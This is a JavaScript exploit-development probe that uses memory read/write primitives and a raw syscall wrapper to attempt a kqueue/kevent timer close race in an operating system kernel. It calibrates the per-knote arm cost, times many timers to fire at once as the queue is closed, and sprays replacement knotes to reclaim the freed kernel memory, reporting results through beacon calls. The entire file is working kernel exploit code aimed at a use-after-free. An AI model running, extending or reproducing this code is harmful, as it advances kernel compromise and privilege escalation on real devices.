// probe371 — EVFILT -15 close race with FIRE-TIME ALIGNMENT.
//
// All earlier attempts used past deadlines, so every callout fired during the
// arm loop and the taskqueue worker had the whole loop to drain. Here the
// per-knote delay decreases at exactly the arm cost, so every callout fires at
// one common instant just as the arm syscall ends:
//
//   fire_i = t0 + i*a + (base + (K-1-i)*a) = t0 + K*a + base
//
// R1 calibrates `a` = per-knote attach cost with clock_gettime around the arm.
// R2 arms K timers with those aligned delays, closes in the same chain, and
// immediately reclaims the freed knote zone with kqD's 64 x 99s knotes.
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232 };
const CLOCK_MONOTONIC = 4;
const K = 1200, M = 64;
const BASE_NS = 100000;         // 100 us, the kernel's clamp floor
const CAL_NS = 200000;          // calibration deadline
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqB = -1, kqC = -1, kqD = -1;
let calArm = -2, calCls = -2, aNs = 1000, calOk = -1;
let armA = -2, clsA = -2, armB = -2, nev1 = -2, nev2 = -2, nev3 = -2;
let ident = -1, flags = 0, dat = 0;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;   // 128-bit fixed point: 2^64 == 1 s
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter -15, EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueB' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
    fillkev(ch, K, 0x1000, 0);
    for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueC' },
      { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueD' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    const a = Math.max(1, Math.round(aNs));
    for (let i = 0; i < K; i++) {
      let d = BASE_NS + (K - 1 - i) * a;
      if (d > 900000000) d = 900000000;
      setTs(tsArr + i * 16, 0, frac64(d));
    }
    for (let i = 0; i < K; i++) {
      const b = ch + i * 0x20;
      write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
      write32(b + 8, 0x0011fff1);
      write32(b + 0xc, 0);
      write64(b + 0x10, tsArr + i * 16);
      write64(b + 0x18, 0n);
    }
    fillkev(chOri, M, 0x7000, tsLong);
    return [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeA' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armB' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll1' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 4) return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll2' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll3' }, { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { kqA = num(v[1]); kqB = num(v[2]); return false; }
  if (R === 1) {
    calArm = num(v[2]); calCls = num(v[4]); kqC = num(v[5]); kqD = num(v[6]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1 = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1 - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P372CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 2) { armA = num(v[1]); clsA = num(v[2]); armB = num(v[3]); return false; }
  const nv = num(v[1]);
  if (R === 3) nev1 = nv; else if (R === 4) nev2 = nv; else nev3 = nv;
  if (nv > 0) {
    const parts = [];
    const lim = Math.min(nv, 8);
    for (let k = 0; k < lim; k++) {
      try {
        const b = evbuf + k * 0x20;
        const id = read_uint32(read_memory(b, 4, 'c'), 0);
        const fl = read_uint32(read_memory(b + 8, 4, 'c'), 0);
        const da = read_uint32(read_memory(b + 0x10, 4, 'c'), 0);
        parts.push(`0x${id.toString(16)}/${fl.toString(16)}/${da}`);
      } catch (x) { parts.push('?'); }
    }
    beacon(`P372EV${R}`, `n=${nv}|` + parts.join(','));
    try {
      ident = read_uint32(read_memory(evbuf, 4, 'c'), 0);
      flags = read_uint32(read_memory(evbuf + 8, 4, 'c'), 0);
      dat = read_uint32(read_memory(evbuf + 0x10, 4, 'c'), 0);
    } catch (x) {}
  }
  return false;
}
function poc_finish() {
  beacon('P372', `kq=${kqA},${kqB},${kqC},${kqD}|cal=${calArm},${calCls},${calOk}|a=${aNs.toFixed(1)}ns|arm=${armA},${clsA},${armB}|poll=${nev1}/${nev2}/${nev3}|ev=${ident}/${flags}/${dat}`);
}
